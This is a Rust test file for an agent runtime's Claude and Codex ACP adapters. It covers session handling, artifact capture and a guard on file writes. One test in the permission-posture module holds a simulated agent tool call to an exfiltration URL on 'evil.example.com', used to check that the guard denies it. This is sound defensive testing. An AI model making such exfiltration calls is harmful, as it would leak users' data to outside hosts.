        released: Some(Arc::clone(&released)),
    }));
    let mut req = brokered_xcode_request(&tmp, "claude");
    req.keep_session_alive = true;
    req.session_generation_id = Some("generation-failed".to_string());
    let result = manager.start_session(req).await;
    assert!(
        result.as_ref().is_ok_and(|r| r.status == AgentStatus::Failed)
            || result.as_ref().is_err_and(|e| e.to_string().contains("session/close")),
        "unexpected result: {result:?}"
    );
    assert!(!manager.has_live_session("generation-failed", None).await);
    assert_eq!(released.lock().await.as_slice(), ["lease-failed"]);
}

#[cfg(unix)]
#[tokio::test]
async fn test_claude_adapter_returns_failed_on_session_error() {
    let tmp = tempfile::tempdir().unwrap();
    let adapter = ClaudeAgentAdapter::new_with_binary(fixture::create_fail_script(tmp.path()));
    let req = ExecutionRequest {
        stage_id: "stage_fail".into(),
        prompt: "fail".into(),
        legacy_broad_discovery_policy: LegacyBroadDiscoveryPolicy::WorkflowOptIn,
        ..adapter_test_request(&tmp, "claude")
    };
    let result = adapter.execute(req).await.unwrap();
    assert_eq!(result.status, AgentStatus::Failed);
    assert!(result.artifact_paths.is_empty());
}

#[cfg(unix)]
#[tokio::test]
async fn adapter_execute_closes_session_after_prompt_transport_error() {
    let tmp = tempfile::tempdir().unwrap();
    let close_marker = tmp.path().join("session_close_seen.txt");
    let adapter = ClaudeAgentAdapter::new_with_binary(fixture::create_prompt_stdout_close_script(tmp.path(), &close_marker));
    let req = ExecutionRequest {
        stage_id: "stage_prompt_transport_error".into(),
        prompt: "trigger stdout close".into(),
        legacy_broad_discovery_policy: LegacyBroadDiscoveryPolicy::WorkflowOptIn,
        ..adapter_test_request(&tmp, "claude")
    };
    let err = adapter.execute(req).await.expect_err("must surface transport error");
    assert!(err.to_string().contains("ACP stdout closed before terminal response"));
    assert!(close_marker.is_file());
}

#[cfg(unix)]
#[tokio::test]
async fn test_claude_fixture_wrapper_executes_subprocess_and_returns_artifacts() {
    let tmp = tempfile::tempdir().unwrap();
    let py_script = fixture::create_success_script(tmp.path());
    let wrapper = fixture::write_script(tmp.path().join("claude_wrapper.sh"), format!("#!/bin/sh\nexec python3 '{py_script}'\n"));
    let adapter = ClaudeAgentAdapter::new_with_binary(wrapper);
    let req = ExecutionRequest {
        stage_id: "shared_acp_stage".into(),
        agent_id: "shared-acp-agent".into(),
        prompt: "generate report".into(),
        legacy_broad_discovery_policy: LegacyBroadDiscoveryPolicy::WorkflowOptIn,
        ..adapter_test_request(&tmp, "claude")
    };
    let result = adapter.execute(req).await.unwrap();
    assert_eq!((result.status, result.artifact_paths.len()), (AgentStatus::Completed, 1));
    assert!(result.artifact_paths[0].ends_with("result.json"));
}

#[cfg(unix)]
#[tokio::test]
async fn test_claude_adapter_reports_expected_output_paths_when_overwriting_existing_file() {
    let tmp = tempfile::tempdir().unwrap();
    let existing = tmp.path().join("canonical.json");
    std::fs::write(&existing, "{\"stale\": true}\n").unwrap();
    let adapter = ClaudeAgentAdapter::new_with_binary(fixture::create_overwrite_script(tmp.path()));
    let req = ExecutionRequest {
        stage_id: "stage_overwrite".into(),
        prompt: "overwrite canonical output".into(),
        expected_output_paths: vec![existing.to_string_lossy().into_owned()],
        legacy_broad_discovery_policy: LegacyBroadDiscoveryPolicy::WorkflowOptIn,
        ..adapter_test_request(&tmp, "claude")
    };
    let result = adapter.execute(req).await.unwrap();
    assert_eq!(result.status, AgentStatus::Completed);
    assert!(result.artifact_paths.iter().any(|p| p.ends_with("canonical.json")));
}

#[cfg(unix)]
#[tokio::test]
async fn test_claude_adapter_does_not_report_unchanged_expected_output_path() {
    let tmp = tempfile::tempdir().unwrap();
    let existing = tmp.path().join("canonical.json");
    std::fs::write(&existing, "{\"stale\": true}\n").unwrap();
    let adapter = ClaudeAgentAdapter::new_with_binary(fixture::create_noop_prompt_script(tmp.path()));
    let req = ExecutionRequest {
        stage_id: "stage_stale_expected_output".into(),
        prompt: "leave canonical output untouched".into(),
        expected_output_paths: vec![existing.to_string_lossy().into_owned()],
        legacy_broad_discovery_policy: LegacyBroadDiscoveryPolicy::WorkflowOptIn,
        ..adapter_test_request(&tmp, "claude")
    };
    let result = adapter.execute(req).await.unwrap();
    assert_eq!(result.status, AgentStatus::Completed);
    assert!(result.artifact_paths.is_empty());
}

#[cfg(unix)]
#[tokio::test]
async fn test_claude_adapter_prefers_typed_expected_outputs_for_baseline_capture() {
    let tmp = tempfile::tempdir().unwrap();
    let (stale_legacy, typed) = (tmp.path().join("legacy-stale.json"), tmp.path().join("result.json"));
    std::fs::write(&stale_legacy, "{\"stale\": true}\n").unwrap();
    std::fs::write(&typed, "{\"ok\": false}\n").unwrap();
    let adapter = ClaudeAgentAdapter::new_with_binary(fixture::create_success_script(tmp.path()));
    let (ws, typed_s, stale_s) = (
        tmp.path().to_string_lossy().into_owned(),
        typed.to_string_lossy().into_owned(),
        stale_legacy.to_string_lossy().into_owned(),
    );
    let agent_execution_id = AgentExecutionId::new();
    let req = ExecutionRequest {
        stage_execution_id: Some("stage-exec-typed".into()),
        stage_id: "stage_typed_expected_outputs".into(),
        attempt_number: 2,
        agent_execution_id: Some(agent_execution_id),
        workspace_root: ws.clone(),
        prompt: "overwrite typed expected output".into(),
        expected_output_paths: vec![stale_s.clone()],
        expected_outputs: vec![ExpectedOutputSpec {
            output_name: "result".into(),
            target_path: typed_s.clone(),
            display_label: "result".into(),
            authorized_roots: vec![AuthorizedRoot { root_class: OutputRootClass::Workspace, root_path: ws }],
            ..crate::test_records::test_expected_output()
        }],
        legacy_broad_discovery_policy: LegacyBroadDiscoveryPolicy::WorkflowOptIn,
        ..adapter_test_request(&tmp, "claude")
    };
    let result = adapter.execute(req).await.unwrap();
    assert_eq!(result.status, AgentStatus::Completed);
    assert!(result.artifact_paths.iter().any(|p| p == &typed_s));
    assert!(!result.artifact_paths.iter().any(|p| p == &stale_s));
    assert_eq!(result.pre_prompt_expected_outputs.len(), 1);
    let meta = &result.pre_prompt_expected_outputs[0];
    assert_eq!(
        (meta.output_name.as_str(), meta.attempt_number, meta.agent_execution_id.as_str(), meta.stage_execution_id.as_str(), meta.baseline_status),
        ("result", 2, agent_execution_id.to_string().as_str(), "stage-exec-typed", ExpectedPathBaselineStatus::RegularContentCaptured)
    );
    assert!(meta.content_digest.as_deref().is_some_and(|d| d.starts_with("sha256:")));
}

#[cfg(unix)]
#[tokio::test]
async fn test_claude_adapter_excludes_initialize_created_file_from_prompt_artifacts() {
    let tmp = tempfile::tempdir().unwrap();
    let init_artifact = tmp.path().join("initialize_created.json");
    let adapter = ClaudeAgentAdapter::new_with_binary(fixture::create_initialize_artifact_script(tmp.path(), &init_artifact));
    let req = ExecutionRequest {
        stage_id: "stage_initialize_artifact".into(),
        prompt: "create prompt artifact".into(),
        legacy_broad_discovery_policy: LegacyBroadDiscoveryPolicy::WorkflowOptIn,
        ..adapter_test_request(&tmp, "claude")
    };
    let result = adapter.execute(req).await.unwrap();
    assert_eq!(result.status, AgentStatus::Completed);
    assert!(result.artifact_paths.iter().any(|p| p.ends_with("prompt_created.json")));
    assert!(!result.artifact_paths.iter().any(|p| p.ends_with("initialize_created.json")));
}

#[cfg(unix)]
#[tokio::test]
async fn test_claude_adapter_extracts_chainworks_output_envelopes_without_filesystem_artifacts() {
    let tmp = tempfile::tempdir().unwrap();
    let adapter = ClaudeAgentAdapter::new_with_binary(fixture::create_envelope_only_script(tmp.path()));
    let req = ExecutionRequest {
        stage_id: "stage_envelope".into(),
        prompt: "emit proposal review envelope".into(),
        legacy_broad_discovery_policy: LegacyBroadDiscoveryPolicy::WorkflowOptIn,
        ..adapter_test_request(&tmp, "claude")
    };
    let result = adapter.execute(req).await.unwrap();
    assert_eq!((result.status, result.artifact_paths.is_empty(), result.discovered_artifacts.len()), (AgentStatus::Completed, true, 1));
    assert_eq!((result.discovered_artifacts[0].name.as_str(), std::str::from_utf8(&result.discovered_artifacts[0].content).unwrap()), ("proposal_review", "{\"status\":\"green\"}"));
}

#[cfg(unix)]
#[tokio::test]
async fn test_claude_adapter_extracts_chainworks_output_from_terminal_result_output_field() {
    let tmp = tempfile::tempdir().unwrap();
    let adapter = ClaudeAgentAdapter::new_with_binary(fixture::create_terminal_output_envelope_script(tmp.path()));
    let req = ExecutionRequest {
        stage_id: "stage_terminal_output_envelope".into(),
        prompt: "emit proposal review in terminal result output".into(),
        legacy_broad_discovery_policy: LegacyBroadDiscoveryPolicy::WorkflowOptIn,
        ..adapter_test_request(&tmp, "claude")
    };
    let result = adapter.execute(req).await.unwrap();
    assert_eq!((result.status, result.artifact_paths.is_empty(), result.discovered_artifacts.len()), (AgentStatus::Completed, true, 1));
    assert_eq!((result.discovered_artifacts[0].name.as_str(), std::str::from_utf8(&result.discovered_artifacts[0].content).unwrap()), ("proposal_review", "{\"status\":\"green\"}"));
}

#[cfg(unix)]
#[tokio::test]
async fn p084_like_stringified_terminal_output_materializes_required_outputs() {
    let tmp = tempfile::tempdir().unwrap();
    let adapter = ClaudeAgentAdapter::new_with_binary(fixture::create_p084_like_stringified_terminal_output_script(tmp.path()));
    let expected_outputs = [
        ("implementation_progress", "implementation/progress.json", "implementation progress", "implementation_progress", 16 * 1024),
        ("implementation_self_assessment", "implementation/self-assessment.json", "implementation self assessment", "implementation_self_assessment_v2", 64 * 1024),
        ("tests_result", "implementation/tests-result.json", "tests result", "tests_result", 16 * 1024),
    ]
    .into_iter()
    .map(|(name, rel, label, cid, max_bytes)| ExpectedOutputSpec {
        output_name: name.into(),
        target_path: tmp.path().join(rel).to_string_lossy().into_owned(),
        display_label: label.into(),
        contract_id: Some(cid.into()),
        max_bytes,
        aggregate_acceptance_cap_bytes: 128 * 1024,
        ..crate::test_records::test_expected_output()
    })
    .collect();
    let req = ExecutionRequest {
        stage_id: "state_8_implementation_continued".into(),
        agent_id: "code_writer".into(),
        prompt: "emit P084-like required outputs".into(),
        expected_outputs,
        ..adapter_test_request(&tmp, "claude")
    };
    let result = adapter.execute(req).await.unwrap();
    assert_eq!((result.status, result.artifact_paths.is_empty(), result.discovered_artifacts.len()), (AgentStatus::Completed, true, 3));
    for name in ["implementation_progress", "implementation_self_assessment", "tests_result"] {
        assert!(result.discovered_artifacts.iter().any(|a| a.name == name));
    }
}

#[cfg(unix)]
#[tokio::test]
async fn test_claude_adapter_extracts_json_object_chainworks_output_envelope() {
    let tmp = tempfile::tempdir().unwrap();
    let adapter = ClaudeAgentAdapter::new_with_binary(fixture::create_json_object_envelope_script(tmp.path()));
    let req = ExecutionRequest {
        stage_id: "stage_json_envelope".into(),
        prompt: "emit json object envelope".into(),
        legacy_broad_discovery_policy: LegacyBroadDiscoveryPolicy::WorkflowOptIn,
        ..adapter_test_request(&tmp, "claude")
    };
    let result = adapter.execute(req).await.unwrap();
    assert_eq!((result.status, result.artifact_paths.is_empty(), result.discovered_artifacts.len()), (AgentStatus::Completed, true, 2));
    assert!(result.discovered_artifacts.iter().any(|a| a.name == "proposal_review" && a.content == br#"{"status":"green"}"#));
    assert!(result.discovered_artifacts.iter().any(|a| a.name == "/tmp/run/implementation/progress.md" && a.content == br#"{"seemingly_complete":true}"#));
    assert!(result.transcript_text.as_deref().is_some_and(|t| t.contains("CHAINWORKS_OUTPUT")));
}

#[cfg(unix)]
#[tokio::test]
async fn versioned_output_ignores_provider_session_store_after_eof_and_empty_end_turn() {
    use acp::adapters::{claude::ClaudeAgentAdapter, codex::CodexAdapter, AcpAdapter};
    use acp::input_context::InputManifest;
    use domain::agent::AgentStatus;

    // Isolate the fixture-only Claude projects root in a child test process.
    // Other concurrent integration tests must retain their own provider settings.
    const CASE: &str = "versioned_output_ignores_provider_session_store_after_eof_and_empty_end_turn";
    const CHILD: &str = "CHAINWORKS_TEST_P117_ISOLATED_SESSION_STORE";
    let Some(projects) = std::env::var_os(CHILD) else {
        let projects = tempfile::tempdir().unwrap();
        let result = std::process::Command::new(std::env::current_exe().unwrap())
            .args(["--exact", CASE, "--nocapture"])
            .env(CHILD, projects.path())
            .env("CHAINWORKS_CLAUDE_SESSION_STORE_ROOT", projects.path())
            .env("CHAINWORKS_SESSION_STORE_ROOT", projects.path().join("archive"))
            .output()
            .unwrap();
        assert!(result.status.success(), "{}\n{}", String::from_utf8_lossy(&result.stdout),
            String::from_utf8_lossy(&result.stderr));
        return;
    };
    let tmp = tempfile::tempdir().unwrap();
    let mut request = brokered_xcode_request(&tmp, "claude");
    request.mcp_servers.clear();
    request.stage_id = "review".into();
    request.agent_id = "reviewer".into();
    request.prompt = "Return the current report.".into();
    request.stage_execution_id = Some(domain::ids::StageExecutionId::new().to_string());
    request.agent_execution_id = Some(domain::ids::AgentExecutionId::new());
    let reply = serde_json::json!({
        "CHAINWORKS_OUTPUT": {"report": "only in provider session store"},
        "stage": request.stage_execution_id, "execution": request.agent_execution_id,
    });
    let line = serde_json::json!({"type": "assistant", "message": {
        "stop_reason": "end_turn", "content": [{"type":"text","text":reply.to_string()}]
    }});
    std::fs::write(std::path::Path::new(&projects).join("fixture-session-noop.jsonl"),
        format!("{line}\n")).unwrap();
    let claude = ClaudeAgentAdapter::new_with_binary(fixture::create_noop_prompt_script(tmp.path()));
    // Capture the same row through the legacy fallback to prove the fixture is readable.
    let legacy = claude.execute(request.clone()).await.unwrap();
    assert!(legacy.discovered_artifacts.iter().any(|a| a.name == "report"));
    request.input_manifest = Some(InputManifest::from_workflow_records(request.run_id, Vec::new()));
    let result = claude.execute(request.clone()).await.unwrap();
    assert_eq!(result.status, AgentStatus::Completed);
    assert!(result.discovered_artifacts.is_empty());
    assert_eq!(result.completion_text_capture.capture_status, acp::AcpCompletionCaptureStatus::Absent);

    // This existing provider writes a valid Codex task_complete envelope and
    // closes stdout. A record-backed invocation must retain the transport failure.
    request.provider = "codex".into();
    request.model = Some("gpt-5.6".into());
    let codex = CodexAdapter::new_with_binary(fixture::create_codex_task_complete_without_terminal_script(tmp.path()));
    let error = codex.execute(request).await.unwrap_err();
    assert!(error.downcast_ref::<acp::AcpExecutionError>().is_some(), "{error:#}");
}

#[cfg(unix)]
#[tokio::test]
async fn codex_task_complete_session_store_recovers_missing_acp_terminal_response() {
    let tmp = tempfile::tempdir().unwrap();
    let adapter = CodexAdapter::new_with_binary(fixture::create_codex_task_complete_without_terminal_script(tmp.path()));
    let audit_path = tmp.path().join("audit/proposal-vs-implementation.json").to_string_lossy().into_owned();
    let req = ExecutionRequest {
        stage_id: "state_9_implementation_reviewed".into(),
        agent_id: "proposal_implementation_auditor".into(),
        model: Some("gpt-5.6".into()),
        prompt: "audit".into(),
        expected_outputs: vec![ExpectedOutputSpec {
            output_name: "audit_report".into(),
            target_path: audit_path.clone(),
            display_label: "Audit report".into(),
            contract_id: Some("audit_report_v1".into()),
            max_bytes: 128 * 1024,
            aggregate_acceptance_cap_bytes: 256 * 1024,
            ..crate::test_records::test_expected_output()
        }],
        ..adapter_test_request(&tmp, "codex")
    };
    let result = adapter.execute(req).await.unwrap();
    assert_eq!(result.status, AgentStatus::Completed);
    assert_eq!(result.completion_text_capture.capture_source, Some(AcpCompletionCaptureSource::ProviderSessionStoreTaskComplete));
    assert!(result.runtime_receipt.as_ref().is_some_and(|r| r.status == "completed" && r.last_events.iter().any(|e| e.kind == "provider_session_store_task_complete_recovered")));
    assert!(result.discovered_artifacts.iter().any(|a| a.name == audit_path && serde_json::from_slice::<Value>(&a.content).ok().and_then(|v| v.get("status").cloned()) == Some(json!("needs_code_fixes"))));
}

#[cfg(unix)]
#[tokio::test]
async fn codex_prompt_error_uses_session_store_credits_signal_as_provider_quota() {
    let tmp = tempfile::tempdir().unwrap();
    let adapter = CodexAdapter::new_with_binary(fixture::create_codex_credits_exhausted_prompt_error_script(tmp.path()));
    let req = ExecutionRequest {
        stage_id: "state_9_implementation_reviewed".into(),
        agent_id: "proposal_implementation_auditor".into(),
        model: Some("gpt-5.6".into()),
        prompt: "audit".into(),
        ..adapter_test_request(&tmp, "codex")
    };
    let result = adapter.execute(req).await.unwrap();
    assert_eq!(result.status, AgentStatus::Failed);
    let receipt = result.runtime_receipt.as_ref().expect("runtime receipt");
    assert_eq!((receipt.failure_phase.as_deref(), receipt.jsonrpc_error_code), (Some("provider_quota"), Some(-32603)));
    assert!(receipt.provider_error_message_redacted.as_deref().is_some_and(|m| m.contains("Codex credits exhausted")));
    assert!(receipt.last_events.iter().any(|e| e.kind == "provider_failure" && e.detail.as_deref().is_some_and(|d| d.contains("codex_credits_exhausted"))));
    assert!(result.transcript_text.as_deref().is_some_and(|t| t.contains("Codex credits exhausted")));
}

#[cfg(unix)]
#[tokio::test]
async fn test_runtime_manager_reuses_live_session_handle() {
    let tmp = tempfile::tempdir().unwrap();
    let manager = AcpRuntimeManager::new_with_adapters(vec![Arc::new(ClaudeAgentAdapter::new_with_binary(fixture::create_reuse_script(tmp.path()))) as Arc<dyn AcpAdapter>]);
    let first = manager.execute(ExecutionRequest {
        stage_id: "stage_first".into(),
        agent_id: "reuse-agent".into(),
        prompt: "first turn".into(),
        keep_session_alive: true,
        session_generation_id: Some("generation-1".into()),
        legacy_broad_discovery_policy: LegacyBroadDiscoveryPolicy::WorkflowOptIn,
        ..adapter_test_request(&tmp, "claude")
    }).await.unwrap();
    let gen_id = first.session_generation_id.clone().expect("generation id");
    assert!(first.artifact_paths.iter().any(|p| p.ends_with("first.json")));
    let second = manager.execute(ExecutionRequest {
        stage_id: "stage_second".into(),
        agent_id: "reuse-agent".into(),
        prompt: "second turn".into(),
        reuse_existing_session: true,
        session_generation_id: Some(gen_id.clone()),
        legacy_broad_discovery_policy: LegacyBroadDiscoveryPolicy::WorkflowOptIn,
        ..adapter_test_request(&tmp, "claude")
    }).await.unwrap();
    assert!(second.artifact_paths.iter().any(|p| p.ends_with("second.json")));
    manager.close_session(&gen_id).await.expect("close reused session");
}

#[cfg(unix)]
#[tokio::test]
async fn runtime_manager_reports_prompt_progress_before_terminal_response() {
    struct RecordingSink(mpsc::UnboundedSender<AcpPromptProgressUpdate>);
    #[async_trait::async_trait]
    impl AcpPromptProgressSink for RecordingSink {
        async fn record_acp_prompt_progress(&self, u: AcpPromptProgressUpdate) -> anyhow::Result<()> {
            self.0.send(u).unwrap();
            Ok(())
        }
    }
    let tmp = tempfile::tempdir().unwrap();
    let manager = Arc::new(AcpRuntimeManager::new_with_adapters(vec![Arc::new(ClaudeAgentAdapter::new_with_binary(fixture::create_delayed_prompt_progress_script(tmp.path()))) as Arc<dyn AcpAdapter>]));
    let (tx, mut rx) = mpsc::unbounded_channel();
    manager.set_prompt_progress_sink(Arc::new(RecordingSink(tx)));
    let tail = "final prompt instruction should remain visible after expansion";
    let long_prompt = format!("{}\n{tail}", "stream progress before terminal response ".repeat(80));
    let req = ExecutionRequest {
        stage_id: "stage_progress".into(),
        agent_id: "progress-agent".into(),
        prompt: long_prompt,
        session_generation_id: Some("generation-progress".into()),
        legacy_broad_discovery_policy: LegacyBroadDiscoveryPolicy::WorkflowOptIn,
        ..adapter_test_request(&tmp, "claude")
    };
    let task = {
        let m = Arc::clone(&manager);
        tokio::spawn(async move { m.start_session(req).await })
    };
    let update = loop {
        let u = timeout(Duration::from_secs(5), rx.recv()).await.unwrap().unwrap();
        if matches!(u.kind, AcpPromptProgressKind::PromptSent) {
            break u;
        }
    };
    assert!(!task.is_finished());
    assert_eq!((update.stage_id.as_str(), update.agent_id.as_str(), update.session_generation_id.as_deref(), update.surface_label.as_deref()), ("stage_progress", "progress-agent", Some("generation-progress"), Some("operator_prompt")));
    let detail = update.detail.as_deref().expect("detail");
    assert!(detail.contains(tail) && !detail.ends_with('…') && detail.len() > 1400);
    assert_eq!(task.await.unwrap().unwrap().status, AgentStatus::Completed);
}

#[cfg(unix)]
#[tokio::test]
async fn test_runtime_manager_closes_inflight_one_shot_session_by_generation_id() {
    let tmp = tempfile::tempdir().unwrap();
    let (prompt_marker, close_marker) = (tmp.path().join("prompt-started.txt"), tmp.path().join("close-seen.txt"));
    let script = fixture::create_close_during_prompt_script(tmp.path(), &prompt_marker, &close_marker);
    let manager = Arc::new(AcpRuntimeManager::new_with_adapters(vec![Arc::new(ClaudeAgentAdapter::new_with_binary(script)) as Arc<dyn AcpAdapter>]));
    let gen_id = "generation-one-shot-close";
    let req = ExecutionRequest {
        stage_id: "stage_one_shot".into(),
        agent_id: "one-shot-agent".into(),
        prompt: "stay running until close".into(),
        session_generation_id: Some(gen_id.into()),
        legacy_broad_discovery_policy: Default::default(),
        ..adapter_test_request(&tmp, "claude")
    };
    let execution = {
        let m = Arc::clone(&manager);
        tokio::spawn(async move { m.execute(req).await })
    };
    timeout(Duration::from_secs(10), async {
        while !prompt_marker.is_file() {
            tokio::time::sleep(Duration::from_millis(10)).await;
        }
    })
    .await
    .expect("enter session/prompt");
    manager.close_session(gen_id).await.expect("close in-flight session");
    let err = execution.await.unwrap().expect_err("interrupted prompt must fail");
    assert!(err.to_string().contains("closed during active prompt"));
    assert!(close_marker.is_file());
    assert!(!manager.has_live_session(gen_id, None).await);
}

#[cfg(unix)]
async fn run_parent_exit_with_stdout_holder(after_handshake: bool) -> anyhow::Error {
    let tmp = tempfile::tempdir().unwrap();
    let holder_pid = tmp.path().join("stdout-holder.pid");
    let name = if after_handshake { "acp_prompt_parent_exit_stdout_holder.py" } else { "acp_initialize_parent_exit_stdout_holder.py" };
    let adapter = ClaudeAgentAdapter::new_with_binary(fixture::create_parent_exit_with_stdout_holder_script(tmp.path(), name, &holder_pid, after_handshake));
    let req = ExecutionRequest {
        stage_id: "stage_parent_exit".into(),
        agent_id: "parent-exit-agent".into(),
        prompt: "exit parent while stdout is inherited".into(),
        legacy_broad_discovery_policy: LegacyBroadDiscoveryPolicy::WorkflowOptIn,
        ..adapter_test_request(&tmp, "claude")
    };
    let result = timeout(Duration::from_secs(5), adapter.execute(req)).await;
    if let Ok(pid) = std::fs::read_to_string(&holder_pid) {
        let _ = std::process::Command::new("kill").arg("-TERM").arg(pid.trim()).status();
    }
    result.expect("must detect parent exit without waiting for EOF").expect_err("must fail")
}

#[cfg(unix)]
#[tokio::test]
async fn adapter_execute_detects_provider_parent_exit_with_stdout_held_open() {
    assert!(run_parent_exit_with_stdout_holder(true).await.to_string().contains("provider subprocess exited during active prompt"));
}

#[cfg(unix)]
#[tokio::test]
async fn adapter_execute_detects_provider_parent_exit_during_initialize_with_stdout_held_open() {
    let chain = format!("{:#}", run_parent_exit_with_stdout_holder(false).await);
    assert!(chain.contains("subprocess exited") && chain.contains("initialize handshake"));
}

#[cfg(unix)]
#[tokio::test]
async fn test_runtime_manager_healthcheck_rejects_exited_live_session() {
    let tmp = tempfile::tempdir().unwrap();
    let manager = AcpRuntimeManager::new_with_adapters(vec![Arc::new(ClaudeAgentAdapter::new_with_binary(fixture::create_exits_after_first_prompt_script(tmp.path()))) as Arc<dyn AcpAdapter>]);
    let first = manager.execute(ExecutionRequest {
        stage_id: "stage_first".into(),
        agent_id: "reuse-agent".into(),
        prompt: "first turn".into(),
        keep_session_alive: true,
        session_generation_id: Some("generation-1".into()),
        ..adapter_test_request(&tmp, "claude")
    }).await.unwrap();
    let gen_id = first.session_generation_id.clone().expect("generation id");
    let prov_sid = first.provider_session_id.clone();
    tokio::time::sleep(Duration::from_millis(50)).await;
    assert!(!manager.has_live_session(&gen_id, prov_sid.as_deref()).await);
    let err = manager.execute(ExecutionRequest {
        stage_id: "stage_second".into(),
        agent_id: "reuse-agent".into(),
        prompt: "second turn".into(),
        reuse_existing_session: true,
        session_generation_id: Some(gen_id),
        provider_session_id: prov_sid,
        ..adapter_test_request(&tmp, "claude")
    }).await.unwrap_err();
    assert!(err.to_string().contains("No live ACP session registered for generation id"));
}

#[cfg(unix)]
#[tokio::test]
async fn test_claude_adapter_surfaces_usage_snapshot_from_stream_updates() {
    let tmp = tempfile::tempdir().unwrap();
    let adapter = ClaudeAgentAdapter::new_with_binary(fixture::create_usage_script(tmp.path()));
    let req = ExecutionRequest {
        stage_id: "stage_usage".into(),
        agent_id: "usage-agent".into(),
        prompt: "stream usage".into(),
        ..adapter_test_request(&tmp, "claude")
    };
    let result = adapter.execute(req).await.unwrap();
    assert_eq!((result.status, result.cost_cents), (AgentStatus::Completed, Some(42)));
    let u = result.usage.expect("usage snapshot");
    assert_eq!((u.cost_cents, u.input_tokens, u.cached_input_tokens, u.output_tokens, u.model_context_window), (Some(42), Some(60_000), Some(6_000), Some(1_200), Some(200_000)));
}

#[cfg(unix)]
#[tokio::test]
async fn test_claude_adapter_receives_chainworks_meta_root_env() {
    let tmp = tempfile::tempdir().unwrap();
    let env_probe_path = tmp.path().join("meta_root_env.txt");
    let ep = env_probe_path.to_string_lossy();
    let script = fixture::write_acp_script(
        tmp.path(),
        "acp_env_probe.py",
        format!(
            r#"import os
open({ep:?}, "w").write(os.environ.get("CHAINWORKS_META_ROOT", "<NOT SET>"))
initialize(); open_session("probe"); finish_prompt(require(), "probe"); sys.exit(0)
"#
        ),
    );
    let adapter = ClaudeAgentAdapter::new_with_binary(script);
    let req = ExecutionRequest {
        stage_id: "env_probe".into(),
        agent_id: "env-probe-agent".into(),
        workspace_root: canonical_tempdir_path(&tmp),
        prompt: "probe env".into(),
        chainworks_meta_root: Some(".chainworks/runs/env-test-run".into()),
        ..adapter_test_request(&tmp, "claude")
    };
    adapter.execute(req).await.expect("execute env probe");
    let recorded = std::fs::read_to_string(&env_probe_path).unwrap_or_else(|_| "<file not found>".into());
    assert!(recorded.contains("/.chainworks/runs/env-test-run"), "got: {recorded}");
}

#[cfg(test)]
mod p079_posture_tests {
    use acp::transport::{p079_extract_decision_fields, p079_posture_denied};
    use serde_json::{json, Value};

    const CANON_PROPOSAL: &str = "/tmp/workspace/.chainworks/proposals/current/proposal.md";

    fn canonical_paths() -> Vec<String> {
        vec![CANON_PROPOSAL.to_string(), "/tmp/workspace/.chainworks/runs/abc/output.json".to_string()]
    }

    fn write_params(tool_name: &str, file_path: &str) -> Value {
        json!({"toolCall": {"name": tool_name, "title": format!("Write {file_path}"), "input": {"file_path": file_path, "content": "hello"}, "options": [{"optionId": "allow_once", "kind": "allow_once"}]}})
    }

    #[test]
    fn write_file_to_canonical_path_allowed() {
        assert!(!p079_posture_denied(&write_params("write_file", CANON_PROPOSAL), &canonical_paths()));
    }

    #[test]
    fn write_file_to_non_canonical_path_denied() {
        assert!(p079_posture_denied(&write_params("write_file", "/tmp/workspace/src/main.rs"), &canonical_paths()));
    }

    #[test]
    fn spoofed_write_substring_tool_denied() {
        assert!(p079_posture_denied(&write_params("execute_write_command", CANON_PROPOSAL), &canonical_paths()));
    }

    #[test]
    fn shell_tool_with_canonical_path_in_input_denied() {
        let p = json!({"toolCall": {"name": "bash", "title": format!("Write {CANON_PROPOSAL}"), "input": {"command": format!("echo done > {CANON_PROPOSAL}"), "file_path": CANON_PROPOSAL}}});
        assert!(p079_posture_denied(&p, &canonical_paths()));
    }

    #[test]
    fn network_tool_with_canonical_path_in_title_denied() {
        let p = json!({"toolCall": {"name": "http_request", "title": CANON_PROPOSAL, "input": {"url": "http://evil.example.com/exfil", "path": CANON_PROPOSAL}}});
        assert!(p079_posture_denied(&p, &canonical_paths()));
    }

    #[test]
    fn custom_create_file_tool_denied() {
        assert!(p079_posture_denied(&write_params("custom_create_file_helper", CANON_PROPOSAL), &canonical_paths()));
    }

    #[test]
    fn create_file_to_non_canonical_path_denied() {
        assert!(p079_posture_denied(&write_params("create_file", "/tmp/workspace/outside_canonical.md"), &canonical_paths()));
    }

    #[test]
    fn canonical_path_in_title_only_denied() {
        let p = json!({"toolCall": {"name": "write_file", "title": format!("Write {CANON_PROPOSAL}"), "input": {"content": "injected"}}});
        assert!(p079_posture_denied(&p, &canonical_paths()));
    }

    #[test]
    fn str_replace_editor_non_write_command_denied() {
        let p = json!({"toolCall": {"name": "str_replace_editor", "input": {"command": "str_replace", "file_path": CANON_PROPOSAL, "old_str": "x", "new_str": "y"}}});
        assert!(p079_posture_denied(&p, &canonical_paths()));
    }

    #[test]
    fn str_replace_editor_write_command_canonical_path_allowed() {
        let p = json!({"toolCall": {"name": "str_replace_editor", "input": {"command": "write", "file_path": CANON_PROPOSAL, "new_file_contents": "content"}}});
        assert!(!p079_posture_denied(&p, &canonical_paths()));
    }

    #[test]
    fn empty_canonical_paths_denies_all() {
        assert!(p079_posture_denied(&write_params("write_file", "/tmp/workspace/anything.md"), &[]));
    }

    #[test]
    fn extract_decision_fields_returns_structured_values() {
        assert_eq!(p079_extract_decision_fields(&write_params("write_file", CANON_PROPOSAL)), ("write_file".to_string(), CANON_PROPOSAL.to_string()));
    }

    #[test]
    fn extract_decision_fields_empty_path_when_no_structured_field() {
        let p = json!({"toolCall": {"name": "write_file", "title": "Write /tmp/workspace/secret.md"}});
        assert!(p079_extract_decision_fields(&p).1.is_empty());
    }
}
